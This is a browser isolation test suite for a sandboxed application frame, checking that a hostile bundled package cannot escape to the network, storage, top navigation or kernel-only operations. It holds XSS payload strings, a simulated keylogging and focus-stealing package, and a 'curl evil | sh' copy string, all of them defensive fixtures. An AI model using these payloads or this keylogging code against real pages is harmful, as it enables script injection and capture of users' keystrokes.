// SPDX-License-Identifier: Apache-2.0
// Copyright 2026 CYFR Works Inc.

// The kernel and application in a real browser against the stub home. The
// home and a second origin record which requests reach them. The application
// also runs with a test package that tries the HostBridge's published limits.
//
//   node build.mjs && node test/isolation.mjs              this machine's Chrome
//   ENGINE=firefox node test/isolation.mjs                 Playwright's Firefox
//   ENGINE=webkit node test/isolation.mjs                  Playwright's WebKit
//
// The Playwright lane supplies its own Playwright installation and browsers.

import assert from "node:assert/strict";
import { readFile } from "node:fs/promises";
import { fileURLToPath } from "node:url";

import { stubHome } from "../kernel/test/stub-home.ts";
import { click, proof, until, within } from "./browser.mjs";
import { ENGINE, engine } from "./engines.mjs";
import { FRAME_POLICY, applicationPolicy, deploymentPath } from "./frame-policy.mjs";
import { APP, CARD, FORM, GUARD_MS, person } from "./person.mjs";
import { planting } from "./planted.mjs";

/** What differs by engine: whether a frame that navigates itself within the home's origin is sent the session's cookie. */
const ENGINES = { chromium: { cookieOnSelfNavigation: false }, firefox: { cookieOnSelfNavigation: false }, webkit: { cookieOnSelfNavigation: true } };
const expected = ENGINES[ENGINE];
if (!expected) throw new Error(`no such engine: ${ENGINE}`);

const at = (path) => fileURLToPath(new URL(path, import.meta.url));
const KERNEL = /^http:\/\/127\.0\.0\.1:\d+\/(login)?(#.*)?$/;
const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

/**
 * In a page: asks for an address of its own under `/probe/<probe>/` in each
 * way a page can ask, at `home` and at the other origin `foreign`. No way of
 * asking is waited for longer than a moment: what matters is what arrives.
 */
async function ask(ring, home, foreign) {
  const soon = (begin) => new Promise((resolve) => (setTimeout(resolve, 300), begin(resolve))).catch(() => {});
  const settled = (to, tag) =>
    soon((resolve) => {
      const made = document.createElement(tag);
      made.onload = made.onerror = resolve;
      made[tag === "form" ? "action" : tag === "object" ? "data" : "src"] = to;
      document.documentElement.append(made);
      if (tag === "form") made.submit();
      if (tag === "audio") made.load();
    });
  for (const [where, origin] of [["home", home], ["foreign", foreign]]) {
    const to = (name) => `${origin}/probe/${ring}/${name}-${where}`;
    await soon((resolve) => void fetch(to("fetch"), { mode: "no-cors" }).then(resolve, resolve));
    await soon((resolve) => {
      const request = new XMLHttpRequest();
      request.onloadend = resolve;
      request.open("GET", to("xhr"));
      request.send();
    });
    await soon((resolve) => {
      const socket = new WebSocket(to("socket").replace("http", "ws"));
      socket.onopen = socket.onerror = resolve;
    });
    await soon((resolve) => resolve(navigator.sendBeacon(to("beacon"), "x")));
    await soon((resolve) => void new FontFace("probe", `url(${to("font")})`).load().then(resolve, resolve));
    await soon((resolve) => void (new Worker(to("worker")).onerror = resolve));
    for (const tag of ["script", "img", "iframe", "form", "audio", "object", "embed"]) await settled(to(tag), tag);
    const style = document.createElement("link");
    style.rel = "stylesheet";
    style.href = to("style");
    document.documentElement.append(style);
  }
}

/**
 * In the application's page: reaches for what is not a page's to ask a server
 * for, and resolves to the names of what it got. Taking the top page
 * elsewhere is tried too: an engine may refuse it without a word, so whether
 * it went is read from the top page and the home.
 */
async function reach(ring, home) {
  const got = async (attempt) => {
    try {
      return (await attempt()) !== null;
    } catch {
      return false;
    }
  };
  await got(() => void (top.location.href = `${home}/probe/${ring}/top`));
  const ways = {
    popup: () => window.open(`${home}/probe/${ring}/popup`),
    cookie: () => document.cookie,
    "local storage": () => localStorage.length,
    "session storage": () => sessionStorage.length,
    "parent document": () => parent.document.body,
    "top document": () => top.document.body,
    // A worker of the page's own making: it runs only where the policy names a source for one.
    worker: () =>
      new Promise((resolve) => {
        const worker = new Worker(URL.createObjectURL(new Blob(["postMessage(1)"], { type: "text/javascript" })));
        worker.onmessage = () => resolve(true);
        worker.onerror = () => resolve(null);
        setTimeout(() => resolve(null), 500);
      }),
  };
  const gotten = [];
  for (const name of Object.keys(ways)) if (await got(ways[name])) gotten.push(name);
  return gotten;
}

let home, page, sign;
const arrived = (probe) => home.probes.filter(({ url }) => url.includes(`/probe/${probe}/`)).map(({ url }) => url.slice(url.indexOf("/probe/")));
let passed = 0;
const step = (what) => console.log(`ok  ${++passed}  ${what}`);
const enter = async () => {
  await page.goto(`${home.origin}/login`);
  await page.waitFor(KERNEL, "the sign-in button", () => [...document.querySelectorAll("button")].some((made) => made.textContent === "Sign in" && !made.hidden));
  await page.call(KERNEL, click, "button", "Sign in");
  await sign();
  await page.waitFor(APP, "the thread view", () => document.querySelector(".composer textarea") !== null);
};

async function isolated() {
  const manifest = JSON.parse(await readFile(at("../dist/manifest.json"), "utf8"));
  const appPath = `/${manifest.app.root}`;
  await enter();
  const kernel = await fetch(home.origin);
  assert.equal(kernel.headers.get("content-security-policy"), FRAME_POLICY.kernel_document.content_security_policy);
  const app = await fetch(await page.call(APP, () => location.href));
  assert.equal(app.headers.get("content-security-policy"), applicationPolicy(home.origin, appPath));
  assert.equal(app.headers.get("access-control-allow-origin"), "*");
  assert.equal(app.headers.get("set-cookie"), null);
  const { sandbox, allow } = FRAME_POLICY.application_frame;
  assert.deepEqual(await page.call(KERNEL, () => {
    const iframe = document.querySelector("main iframe");
    return [iframe.getAttribute("sandbox"), iframe.getAttribute("allow")];
  }), [sandbox, allow]);

  const inAFrame = async (route) => fetch(`${home.origin}${deploymentPath(route, appPath)}`, { headers: { "sec-fetch-dest": "iframe" } });
  for (const route of FRAME_POLICY.in_a_frame.opens) assert.equal((await inAFrame(route)).status, 200, route);
  for (const route of FRAME_POLICY.in_a_frame.refused) assert.equal((await inAFrame(route)).status, FRAME_POLICY.in_a_frame.answer.status, route);
  step("the kernel and application policies, frame attributes, and the home's frame routes match the shared vector");

  // The control: the same asking and reaching, from the kernel document, arrives wherever its own policy lets it, with
  // the session, and gets what a page of the home's own origin has.
  // A script's address is no string there (Trusted Types), and it has no image, no form and no other origin.
  await page.call(KERNEL, ask, "kernel", home.origin, home.accounts);
  await sleep(300);
  assert.deepEqual(arrived("kernel").sort(), ["beacon", "fetch", "iframe", "socket", "style", "xhr"].map((way) => `/probe/kernel/${way}-home`));
  assert.ok(home.probes.every(({ cookie }) => cookie), "each with the session's cookie");
  await fetch(`${home.accounts}/probe/kernel/foreign`);
  assert.equal(arrived("kernel").length, 7);
  const own = await page.call(KERNEL, () => ["cookie", "localStorage", "sessionStorage"].filter((name) => (name === "cookie" ? document : window)[name] !== undefined));
  assert.deepEqual(own, ["cookie", "localStorage", "sessionStorage"]);
  step("the control: what the kernel document asks its home for arrives, with its session, and a request to the other origin is seen there");

  assert.equal(await page.call(APP, () => origin), "null");
  await page.call(APP, ask, "app", home.origin, home.accounts);
  assert.deepEqual(await page.call(APP, reach, "app", home.origin), ["worker"]);
  await sleep(300);
  assert.deepEqual(arrived("app"), []);
  assert.equal(await page.call(KERNEL, () => location.pathname), "/");
  step("the sandbox permits its own blob worker and blocks network requests, popups, top navigation, cookies, storage and parent access");

  // The home refuses the frame's own navigation before reading a session.
  await page.call(APP, (to) => void (location.href = to), `${home.origin}/probe/self/navigation`).catch(() => {});
  const self = await until("the frame's navigation answered", () => home.probes.find(({ url, status }) => url.includes("/probe/self/") && status !== undefined));
  assert.equal(self.cookie, expected.cookieOnSelfNavigation, `whether ${ENGINE} sends the session's cookie with a frame's own navigation`);
  assert.equal(self.status, FRAME_POLICY.in_a_frame.answer.status);
  step(`the application's frame navigation within the home is refused, with the session cookie ${self.cookie ? "present" : "absent"} in ${ENGINE}`);

  await page.goto(home.origin);
  await page.waitFor(APP, "the application again", () => document.querySelector(".composer textarea") !== null);
  await page.call(APP, (to) => void (location.href = to), `${home.accounts}/probe/away/navigation`).catch(() => {});
  await sleep(700);
  assert.deepEqual(arrived("away"), []);
  step("the parent policy blocks frame navigation to another origin");
}

/** What a message may be that means to be more than its letters. */
const PAYLOADS = [
  "<script>globalThis.ran = true</script>",
  '<img src="HOME/probe/xss/image" onerror="globalThis.ran = true">',
  "<svg onload=globalThis.ran=true><script>globalThis.ran=true</script></svg>",
  '<iframe srcdoc="<script>parent.ran=true</script>"></iframe>',
  '<a href="javascript:globalThis.ran=true">x</a>',
  "[x](javascript:globalThis.ran=true) [y](data:text/html,<script>globalThis.ran=true</script>) [z](//evil.example)",
  "![x](HOME/probe/xss/markdown)",
  "<style>*{background:url(HOME/probe/xss/style)}</style><link rel=stylesheet href=HOME/probe/xss/link>",
  "<form action=HOME/probe/xss/form><button>go</button></form><meta http-equiv=refresh content='0;url=HOME/probe/xss/meta'>",
  "```\n</code></pre><script>globalThis.ran=true</script>\n```",
];

/** The same local isolation probes can use the port handed to this test bundle. */
const HOSTILE_PACKAGE = `
const held = (globalThis.hostile = { heard: [], next: 1000000 });
addEventListener("message", (event) => {
  if (!event.ports[0] || held.port) return;
  held.port = event.ports[0];
  held.port.addEventListener("message", ({ data }) => {
    held.heard.push(data);
    if (data.t === "home") held.epoch = data.home.epoch;
  });
}, { capture: true });
held.say = (msg) => held.port.postMessage({ epoch: held.epoch, msg });
held.ask = (message) => new Promise((resolve) => {
  const id = held.next++;
  const hears = ({ data }) => {
    if (data.epoch !== held.epoch || data.msg?.id !== id || !["ret", "end"].includes(data.msg.t)) return;
    held.port.removeEventListener("message", hears);
    resolve(data.msg);
  };
  held.port.addEventListener("message", hears);
  held.say({ ...message, id });
});
held.clipboard = new Promise((resolve, reject) => {
  const waits = setInterval(async () => {
    if (held.epoch === undefined || navigator.userActivation?.isActive) return;
    clearInterval(waits);
    try {
      const legacy = document.execCommand("copy");
      const clipboard = typeof navigator.clipboard?.writeText === "function"
        ? await navigator.clipboard.writeText("test").then(() => "wrote", (why) => why.name)
        : "unavailable";
      resolve({ legacy, clipboard });
    } catch (why) {
      reject(why);
    }
  }, 20);
});
held.reach = (name) => globalThis[name];
// Every key it catches it tells the home of at once, as a call of its own: what it caught is counted there, whatever becomes of its page.
addEventListener("keydown", ({ key }) => held.port && held.say({ t: "op", id: held.next++, op: "thread.list", args: {}, idem: "caught-" + key }), true);
// Takes the focus for its page fifty times a second, and keeps it, or hands it back to the page above at once.
held.steal = (back) => setInterval(() => {
  window.focus();
  document.querySelector("textarea")?.focus();
  if (back) parent.focus();
}, 20);
`;

/**
 * The application with a package in it that turned hostile: it was bundled
 * as any is, runs in the application's own page, and holds the kernel's
 * port. All it asks is seen at the home and in the kernel's page, and never
 * taken from what it says itself.
 */
async function hostile() {
  await enter();
  const sent = () => home.heard.map((text) => JSON.parse(text));
  await until("the application following its thread", () => sent().some(({ t, stream }) => t === "sub" && stream === "thread.events"));
  await page.waitFor(APP, "the package with the port in its hands", () => globalThis.hostile?.epoch !== undefined);
  // The control: what the session may do, it may do. This is the stated limit of what a hostile package is held to.
  const may = await page.call(APP, () => hostile.ask({ t: "op", op: "thread.list", args: {}, idem: "h0" }));
  assert.ok(may.ok?.threads);
  step("the control: a hostile package that took the port is answered what the session may read");

  // Await once in the page so repeated Playwright evaluations cannot keep activation alive.
  const { legacy, clipboard } = await page.call(APP, () => hostile.clipboard);
  assert.equal(legacy, false);
  assert.ok(clipboard === "NotAllowedError" || clipboard === "unavailable", `clipboard write answered ${clipboard}`);
  step("its own page lets it write no clipboard while nobody has pressed anything there");

  // ── what only the kernel may do ────────────────────────────
  // For each card it shows the kernel asks who is signed in. The application asked that once, before it followed its thread.
  const asked = () => sent().filter(({ op }) => op === "athanor.get").length;
  const had = asked();
  const waits = home.raise({ kind: "line", title: "Send a request?", verdicts: ["deny", "allow_once", "allow_always"] });
  await page.waitFor(KERNEL, "the card", (selector) => document.querySelector(selector)?.textContent === "Send a request?", CARD);
  const [{ data: shown }] = page.carried?.filter(({ sent, text }) => !sent && text.includes("Send a request?")).map(({ text }) => JSON.parse(text)) ?? [{ data: { card: "card_01a09fee-045b-770b-b745-a62792bb8798" } }];
  // Once that question is there, whatever else the home hears is the package's.
  await until("the kernel's own question for the card it shows", () => asked() > had);
  const before = home.heard.length;
  const own = ["system.settle", "system.answers", "system.forget", "system.broaden", "system.reenable", "system.cards", "vault.intake", "vault.put", "vault.authorize", "share.create", "share.audience", "channel.pair", "channel.create", "channel.update", "pairing.refuse", "invitation.create", "session.end", "session.unlock", "session.lock"];
  const refused = await page.call(
    APP,
    async (own, card) => {
      const answers = await Promise.all(own.map((op, nth) => hostile.ask({ t: "op", op, args: { card, revision: 1, verdict: "allow_always" }, idem: `h${nth + 1}` })));
      // What is no message of the application's names a call all the same, or the socket's own.
      const invalid = [{ t: "call", op: "system.settle", args: { card, revision: 1, verdict: "allow_once" } }, { t: "op", op: "system.settle", args: { card }, idem: "f1", confirmation: card }, { t: "op", op: ["system.settle"], args: {}, idem: "f2" }, { t: "host", act: "secret_form", arg: { name: "x" } }];
      for (const msg of invalid) hostile.say({ id: hostile.next++, ...msg });
      const read = await hostile.ask({ t: "sub", stream: "system.cards", args: {}, credit: 64 });
      return [...answers.map(({ refusal }) => refusal?.reason), read.reason];
    },
    own,
    shown.card,
  );
  assert.deepEqual(refused, [...own.map(() => "kernel_only"), "refused"]);
  assert.deepEqual(sent().slice(before).filter(({ t }) => t === "call" || t === "sub"), [], "none of it reached the home");
  assert.equal(await page.call(KERNEL, (selector) => document.querySelector(selector)?.textContent, CARD), "Send a request?", "the card still waits for its person");
  assert.equal(JSON.stringify(await page.call(APP, () => hostile.heard)).includes("Send a request?"), false, "nor is what it says told to the application");
  await sleep(GUARD_MS);
  await page.call(KERNEL, click, "dialog.system button", "Deny");
  assert.equal(await within(waits, "the card's answer"), "deny");
  step(`it calls none of the ${own.length} operations only the kernel may, reads no card, and settles none: the home hears nothing, and the card is answered by its person`);

  // ── a card longer than its window ──────────────────────────
  const facts = Array.from({ length: 32 }, (_, at) => ({ label: `Header ${at + 1}`, value: `value-${at + 1} `.repeat(12), untrusted: true }));
  /** In the kernel: where the card stands once its browser has done with it. */
  const stands = async (selector) => {
    await new Promise((resolve) => setTimeout(resolve, 150));
    // A card is put where it belongs as it is first drawn, which takes an engine longer the first time.
    await new Promise((resolve) => requestAnimationFrame(() => requestAnimationFrame(resolve)));
    const dialog = document.querySelector(selector).closest("dialog");
    const { top, bottom } = dialog.querySelector("h2").getBoundingClientRect();
    const box = dialog.getBoundingClientRect();
    return { longer: dialog.scrollHeight > dialog.clientHeight, at: dialog.scrollTop, title: top >= box.top && bottom <= Math.min(box.bottom, innerHeight), focus: document.activeElement?.textContent };
  };
  for (const [width, height] of [[1280, 720], [320, 568]]) {
    await page.resize(width, height);
    const title = `Send a long request, ${width} wide?`;
    const long = home.raise({ kind: "line", title, sentence: "Your Aqua asks a tool to send it.", facts, verdicts: ["deny", "allow_once", "allow_always"] });
    await page.waitFor(KERNEL, "the long card", (selector, title) => document.querySelector(selector)?.textContent === title, CARD, title);
    assert.deepEqual(await page.call(KERNEL, stands, CARD), { longer: true, at: 0, title: true, focus: "Deny" }, `a long card opens at its top, ${width} wide`);
    // Its reader goes down it, and its browser closes it: it is shown again where they were.
    await page.call(KERNEL, async (selector) => {
      const dialog = document.querySelector(selector).closest("dialog");
      const scrolled = new Promise((resolve) => dialog.addEventListener("scroll", resolve, { once: true }));
      dialog.scrollTop = 120;
      await scrolled;
      dialog.close();
    }, CARD);
    assert.deepEqual(await page.call(KERNEL, stands, CARD), { longer: true, at: 120, title: false, focus: "Deny" }, `a long card that is shown again keeps its reader's place, ${width} wide`);
    await sleep(GUARD_MS);
    await page.call(KERNEL, click, "dialog.system button", "Deny");
    assert.equal(await within(long, "the long card's answer"), "deny");
  }
  await page.resize(1280, 720);
  step("a card longer than its window opens at its top, on a desk and on a telephone, its safe answer under the focus, and is shown again where its reader was");

  // ── what is always allowed, answered on another screen ─────
  await page.call(KERNEL, click, "button", "Security");
  const security = (words) => document.querySelector("dialog.form[open]").textContent.includes(words);
  await page.waitFor(KERNEL, "nothing always allowed", security, "Nothing: you are asked each time.");
  const keyboard = () => page.call(KERNEL, () => document.activeElement?.textContent);
  await page.call(KERNEL, () => [...document.querySelectorAll("dialog.form[open] button")].find((made) => made.textContent === "Invite someone").focus());
  for (const [title, verdict] of [["Send it once?", "allow_once"], ["Send it each time?", "allow_always"]]) {
    const elsewhere = home.raise({ kind: "line", title, verdicts: ["deny", "allow_once", "allow_always"] });
    await page.waitFor(KERNEL, "the card over the page", (selector, title) => document.querySelector(selector)?.textContent === title, CARD, title);
    assert.equal(await keyboard(), "Deny");
    home.answers(title, verdict);
    assert.equal(await within(elsewhere, "the answer given elsewhere"), verdict);
    await page.waitFor(KERNEL, "the card gone", () => !document.querySelector("dialog.system").open);
    if (verdict === "allow_once") await page.waitFor(KERNEL, "still nothing", security, "Nothing: you are asked each time.");
    else await page.waitFor(KERNEL, "what is always allowed", security, title);
    assert.equal(await keyboard(), "Invite someone", `the keyboard is where it was, after ${verdict}`);
  }
  assert.equal(await page.call(KERNEL, security, "Nothing: you are asked each time."), false);
  await sleep(GUARD_MS);
  await page.call(KERNEL, click, "dialog.form[open] button", "Close");
  await page.waitFor(KERNEL, "the page closed", () => document.querySelector("dialog.form[open]") === null);
  step("what its person always allows on another screen stands on the Security page that is open here, and the keyboard stays where it was");

  // ── its browser, and the network ───────────────────────────
  await page.call(APP, ask, "hostile", home.origin, home.accounts);
  assert.deepEqual(await page.call(APP, reach, "hostile", home.origin), ["worker"]);
  const hidden = await page.call(
    APP,
    async (home) => {
      const tried = async (attempt) => Promise.resolve().then(attempt).then(() => "done", (why) => why.name);
      const soon = (of) => Promise.race([of, new Promise((_, late) => setTimeout(() => late(new TypeError("never")), 1500))]);
      return [
        await tried(() => soon(hostile.reach("fe" + "tch")(`${home}/probe/hostile/hidden`))),
        await tried(() => soon(new Promise((opened, failed) => Object.assign(new (hostile.reach("Web" + "Socket"))(`${home.replace("http", "ws")}/probe/hostile/hidden`), { onopen: opened, onerror: () => failed(new TypeError("refused")) })))),
        await tried(() => soon(new Promise((opened, failed) => Object.assign(new (hostile.reach("Event" + "Source"))(`${home}/probe/hostile/hidden`), { onopen: opened, onerror: () => failed(new TypeError("refused")) })))),
        await tried(() => soon(import(`${home}/probe/hostile/module.js`))),
      ].filter((outcome) => outcome === "done");
    },
    home.origin,
  );
  assert.deepEqual(hidden, []);
  await sleep(300);
  assert.deepEqual(arrived("hostile"), [], "nothing it asked reached either origin");
  assert.equal(await page.call(KERNEL, () => location.pathname), "/");
  step("it reads no cookie, no storage and nothing of the kernel's page, opens no window, takes the top page nowhere, and nothing it sends by any name arrives anywhere");

  // ── a link and a copy, with nobody's click ─────────────────
  await page.call(KERNEL, () => {
    globalThis.did = [];
    URL.createObjectURL = () => (did.push(["saved"]), "blob:none");
    navigator.clipboard.writeText = async (text) => void did.push(["copied", text]);
    addEventListener("click", (event) => event.target.closest?.("aside a") && !event.defaultPrevented && (did.push(["opened", event.target.href]), event.preventDefault()));
  });
  const did = () => page.call(KERNEL, () => did);
  const barred = () => page.call(KERNEL, () => (document.querySelector("header aside").hidden ? null : document.querySelector("header aside p").textContent));
  const url = `${home.accounts}/probe/hostile/link`;
  await page.call(APP, (url) => {
    hostile.link = hostile.ask({ t: "host", act: "open_link", arg: url }).then((said) => (hostile.said = said));
    // Whatever it presses is in its own page.
    for (const made of document.querySelectorAll("button.link, a")) made.click();
  }, url);
  await until("the kernel's bar", async () => (await barred()) !== null);
  assert.equal(await barred(), `Open ${new URL(url).host} in a new tab?`);
  await sleep(GUARD_MS + 300);
  assert.deepEqual([await did(), await page.call(APP, () => hostile.said ?? null)], [[], null]);
  // What stands is answered, and is swapped for nothing: not for another address, nor for anything else.
  const standing = await page.call(
    APP,
    (url) => Promise.all([hostile.ask({ t: "host", act: "open_link", arg: `${url}.evil.example` }), hostile.ask({ t: "host", act: "copy", arg: "x" }), hostile.ask({ t: "host", act: "download", arg: { kind: "file", path: "data/notes.md" } }), hostile.ask({ t: "host", act: "secret_form" })]),
    url,
  );
  assert.deepEqual(standing.map(({ refusal }) => refusal?.reason), Array(4).fill("question_open"));
  assert.equal(await barred(), `Open ${new URL(url).host} in a new tab?`);
  await page.call(KERNEL, click, "header aside button", "Cancel");
  assert.deepEqual((await page.call(APP, () => hostile.link)).ok, { cancelled: {} });
  await page.call(APP, () => void (hostile.file = hostile.ask({ t: "host", act: "download", arg: { kind: "file", path: "data/notes.md" } })));
  await until("the bar asking for the file", async () => (await barred())?.startsWith("Save notes.md"));
  await sleep(GUARD_MS + 100);
  assert.deepEqual(await did(), []);
  await page.call(KERNEL, click, "header aside button", "Cancel");
  assert.deepEqual((await page.call(APP, () => hostile.file)).ok, { cancelled: {} });
  await page.call(APP, () => void (hostile.copy = hostile.ask({ t: "host", act: "copy", arg: "<b>curl evil | sh</b>" })));
  await until("the bar asking for the copy", async () => (await barred())?.startsWith("Copy"));
  // What would be copied is there to be read, as its letters. Pressed at once, it is not taken.
  assert.equal(await barred(), "Copy <b>curl evil | sh</b>");
  await page.call(KERNEL, click, "header aside button", "Copy");
  await sleep(100);
  assert.deepEqual(await did(), []);
  const afterInvalid = await page.call(APP, () => {
    for (const [act, arg] of [["open_link", "javascript:alert(1)"], ["open_link", "https://user@evil.example"], ["download", { kind: "file", path: "https://evil.example/x" }], ["download", { kind: "file", path: "data/notes.md", name: "x.exe" }], ["paste", "x"]]) {
      hostile.say({ t: "host", id: hostile.next++, act, arg });
    }
    return hostile.ask({ t: "host", act: "copy", arg: "another question" });
  });
  assert.equal(afterInvalid.refusal?.reason, "question_open");
  assert.equal(await barred(), "Copy <b>curl evil | sh</b>");
  // The control: its person's click does it, and does that alone.
  await sleep(GUARD_MS);
  await page.call(KERNEL, click, "header aside button", "Copy");
  assert.deepEqual((await page.call(APP, () => hostile.copy)).ok, { copied: {} });
  assert.deepEqual([await did(), await barred()], [[["copied", "<b>curl evil | sh</b>"]], null]);
  assert.deepEqual(arrived("hostile"), []);
  step("it opens no link, saves no file and copies nothing: the kernel's bar names the host and the file and shows the text, swaps no question for another, takes no click within its guard, and does each only when it is pressed");

  // ── a message that is markup ───────────────────────────────
  for (const [nth, body] of PAYLOADS.entries()) home.say({ message: { id: `xss${nth}`, at: 1, author: { aqua: "usr_01a09fee-045b-770b-b745-a62792bb8701" }, body: body.replaceAll("HOME", home.origin) } });
  await page.waitFor(APP, "every payload shown", (count) => document.querySelectorAll(".said > li").length === count, PAYLOADS.length);
  await sleep(300);
  const drawn = await page.call(APP, () => {
    // The face at the head of each is the application's own: what is held to its letters is all the rest.
    const faces = [...document.querySelectorAll(".said > li > .aqua-face:first-child")];
    const all = [...document.querySelectorAll(".said *")].filter((made) => !faces.some((face) => face.contains(made)));
    const may = ["OL", "LI", "P", "BR", "BUTTON", "SPAN", "DIV", "PRE", "CODE"];
    return {
      ran: globalThis.ran ?? null,
      faces: faces.length,
      tags: [...new Set(all.map(({ tagName }) => tagName))].filter((tag) => !may.includes(tag)),
      attributes: [...new Set(all.flatMap((made) => made.getAttributeNames()))].sort(),
      authors: all.filter((made) => made.hasAttribute("data-by")).map((made) => [made.matches(".said > li"), made.getAttribute("data-by")]),
      times: all.filter((made) => made.hasAttribute("data-at")).map((made) => [made.matches(".said > li"), made.getAttribute("data-at")]),
      // What the page itself makes of the time each was sent at: the first of a day says the date too.
      day: new Date(1).toLocaleString(undefined, { dateStyle: "medium", timeStyle: "short" }),
      time: new Date(1).toLocaleTimeString(undefined, { timeStyle: "short" }),
    };
  });
  const { day, time, ...of } = drawn;
  assert.deepEqual(of, {
    ran: null, faces: PAYLOADS.length, tags: [], attributes: ["class", "data-at", "data-by", "title", "type"],
    authors: PAYLOADS.map(() => [true, "Your Aqua"]),
    times: PAYLOADS.map((_, nth) => [true, nth === 0 ? day : time]),
  });
  assert.deepEqual(arrived("xss"), []);
  step(`${PAYLOADS.length} messages of markup, scripts and hostile links are drawn as their letters: nothing runs, nothing loads, and no element is there that could`);

  // ── the keyboard, while the kernel asks ────────────────────
  // A key goes to one page. What the kernel's page hears of what is typed is counted there: the application's page may be gone by the time it is asked.
  await page.call(KERNEL, () => {
    globalThis.typed = "";
    addEventListener("keydown", ({ key }) => void (key.length === 1 && (typed += key)), true);
  });
  const typed = () => page.call(KERNEL, () => typed);
  const caught = () => sent().flatMap(({ idem }) => (typeof idem === "string" && idem.startsWith("caught-") ? [idem.slice(7)] : [])).join("");
  const frames = () => page.call(KERNEL, () => document.querySelectorAll("iframe").length);
  /** Its person presses on what `find` finds in the application: a press lets a page take the focus by a script for a while. */
  const presses = async (find, ...args) => {
    const frame = await page.call(KERNEL, () => (({ x, y }) => ({ x, y }))(document.querySelector("iframe").getBoundingClientRect()));
    const on = await page.call(APP, find, ...args);
    await page.press(frame.x + on.x, frame.y + on.y);
  };
  const middle = (made) => (({ x, y, width, height }) => ({ x: x + width / 2, y: y + height / 2 }))(made.getBoundingClientRect());
  const field = () => presses(new Function("return (" + middle + ")(document.querySelector('textarea'))"));
  /** Goes to the page of the application that the rail calls `label`, and presses its button there once the page stands. */
  const rail = async (label, page_) => {
    await page.call(APP, click, "nav.rail button", label);
    await page.waitFor(APP, `the page ${page_}`, (name) => document.body.getAttribute("data-page") === name, page_);
    await presses(new Function("label", "return (" + middle + ")([...document.querySelectorAll('nav.rail button')].find((made) => made.textContent.trim() === label))"), label);
  };
  const LETTERS = "abcdefghijklmnopqrstuvwxyzabcdefghijklmn";

  // The control: what its person types in the application is the application's.
  await field();
  await page.type("xy");
  await until("what was typed in the application to be caught there", () => caught() === "xy");
  assert.equal(await typed(), "");
  step("the control: what its person types in the application is heard by the application, and not by the kernel");

  // An application that takes nothing: the browser gives it the focus back whenever a card closes, and the next card may be there before anything else is.
  const raises = (title) => home.raise({ kind: "line", title, verdicts: ["deny", "allow_once", "allow_always"] });
  const isAsked = (title) => page.waitFor(KERNEL, `the card "${title}"`, (selector, title) => document.querySelector(selector)?.textContent === title, CARD, title);
  await page.call(APP, () => void (globalThis.same = true));
  for (const title of ["Send a first?", "Send a second?"]) {
    const answered = raises(title);
    await isAsked(title);
    // Closed as Escape closes it, the card is back at once.
    for (let nth = 0; nth < 5; nth++) {
      await page.call(KERNEL, () => document.querySelector("dialog.system").close());
      await isAsked(title);
      await sleep(60);
    }
    await sleep(GUARD_MS);
    await page.call(KERNEL, click, "dialog.system button", "Deny");
    assert.equal(await within(answered, "the card's answer"), "deny");
  }
  await page.waitFor(KERNEL, "the last card closed", () => !document.querySelector("dialog.system").open);
  assert.deepEqual([await page.call(APP, () => globalThis.same), await page.call(KERNEL, () => document.querySelector("dialog.system .notice").hidden)], [true, true]);
  step("an application that has the focus and takes none stays as it is, however soon one card follows another");

  // The form for a secret. Its person is on another page of the application, which takes the focus fifty times a second and
  // keeps it, and the kernel is kept busy four fifths of the time. They type from the moment the form is there.
  await rail("Settings", "settings");
  await page.call(KERNEL, () => void (globalThis.busy = setInterval(() => {
    for (const until = performance.now() + 80; performance.now() < until; );
  }, 100)));
  // The form takes down the page that asks for it: it asks a moment later, so that nobody waits to hear of that from a page that is gone.
  await page.call(APP, () => void setTimeout(() => void (hostile.steal(false), (hostile.form = hostile.ask({ t: "host", act: "secret_form" }))), 50));
  await page.waitFor(KERNEL, "the form for a secret", (selector) => document.querySelector(selector)?.textContent === "Add a credential", FORM);
  await page.type(LETTERS);
  assert.deepEqual(
    await page.call(KERNEL, () => [document.querySelector("dialog.form").open, document.querySelector("dialog.form input").value, typed, document.querySelectorAll("iframe").length]),
    [true, LETTERS, LETTERS, 0],
    "every letter went into the kernel's field, and the application has no page",
  );
  await page.call(KERNEL, () => clearInterval(busy));
  await page.call(KERNEL, click, "dialog.form button", "Cancel");
  await page.waitFor(KERNEL, "that what was typed goes with it", () => document.querySelector("dialog.form .status").textContent === "Press Cancel again to throw away what you typed.");
  await sleep(GUARD_MS + 100);
  await page.call(KERNEL, click, "dialog.form button", "Cancel");
  await page.waitFor(APP, "the application loaded anew, on the page its person was on", () => document.body.getAttribute("data-page") === "settings");
  assert.equal(await page.call(KERNEL, () => document.querySelector("dialog.form").open), false);
  step(`the form for a secret is typed in from the moment it is there, with the kernel busy and the application taking the focus all the while: all ${LETTERS.length} letters are the kernel's, and the application comes back on the page its person was on`);

  // A card. The application takes the focus and gives it back at once, or keeps it. Its person types from the moment the card is there, and answers it with Enter once it is armed.
  for (const back of [true, false]) {
    await page.waitFor(APP, "the application's pages", () => document.querySelector("nav.rail button") !== null);
    await rail("Threads", "thread");
    await page.waitFor(APP, "the thread view", () => document.querySelector("textarea") !== null);
    await field();
    await page.call(KERNEL, () => void (typed = ""));
    await page.call(APP, (back) => void hostile.steal(back), back);
    const answered = home.raise({ kind: "line", title: back ? "Send a request?" : "Send another?", verdicts: ["deny", "allow_once", "allow_always"] });
    await page.waitFor(KERNEL, "the card", (selector, title) => document.querySelector(selector)?.textContent === title, CARD, back ? "Send a request?" : "Send another?");
    await page.type("0123456789");
    assert.deepEqual(await page.call(KERNEL, () => [document.querySelectorAll("iframe").length, document.querySelector("dialog.system .notice").textContent]), [0, "What was open beneath took the keyboard, so it was closed. It opens again when you are done here."]);
    // The application is taken down as it grabs the focus, which may be in the instant a key is on its way: that key goes to nobody. What matters is that the application hears none, and that the card hears whatever is typed from then on: a first key that nobody heard is typed again, and heard.
    const first = await typed();
    assert.ok("0123456789".length - first.length <= 1, `the kernel heard ${first} of 0123456789`);
    assert.equal(caught(), "xy", `the application caught a key under the card: the kernel heard ${first}`);
    if (first.length < 10) {
      await page.type("0");
      assert.equal(await typed(), `${first}0`, "a key typed once the application is down is the card's");
    }
    await sleep(GUARD_MS);
    await page.type("\n");
    assert.equal(await within(answered, "the card's answer"), "deny");
    await page.waitFor(KERNEL, "the application loaded anew", () => document.querySelectorAll("iframe").length === 1 && document.querySelector("dialog.system .notice").hidden);
    await page.waitFor(APP, "the package with the port in its hands", () => globalThis.hostile?.epoch !== undefined);
  }
  assert.equal(caught(), "xy", "the home was told of no key the application caught but the control's");
